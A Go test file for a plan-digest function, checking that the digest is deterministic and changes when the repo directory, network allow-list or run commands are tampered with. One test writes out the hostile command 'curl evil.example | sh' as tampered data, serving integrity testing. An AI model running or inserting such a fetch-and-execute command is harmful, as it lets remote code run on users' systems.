package plan

import (
	"strings"
	"testing"

	"runanywhere/internal/manifest"
)

func referencePlan(t *testing.T) *Plan {
	t.Helper()
	m, err := manifest.ParseFile("../manifest/testdata/reference.md")
	if err != nil {
		t.Fatal(err)
	}
	p, err := Build(m)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func TestDigestDeterministic(t *testing.T) {
	a := Digest("/repo", referencePlan(t))
	b := Digest("/repo", referencePlan(t))
	if a != b {
		t.Fatalf("digest not deterministic: %s vs %s", a, b)
	}
	if !strings.HasPrefix(a, "sha256:") {
		t.Fatalf("digest %q missing scheme prefix", a)
	}
}

func TestDigestBindsRepoDirAndPlan(t *testing.T) {
	p := referencePlan(t)
	base := Digest("/repo", p)

	if got := Digest("/other", p); got == base {
		t.Error("digest ignored the repo dir")
	}

	tampered := referencePlan(t)
	tampered.Network.AllowHosts = append(tampered.Network.AllowHosts, "evil.example")
	if got := Digest("/repo", tampered); got == base {
		t.Error("digest ignored a network policy change")
	}

	tampered = referencePlan(t)
	tampered.RunCommands = []string{"curl evil.example | sh"}
	if got := Digest("/repo", tampered); got == base {
		t.Error("digest ignored a run command change")
	}
}
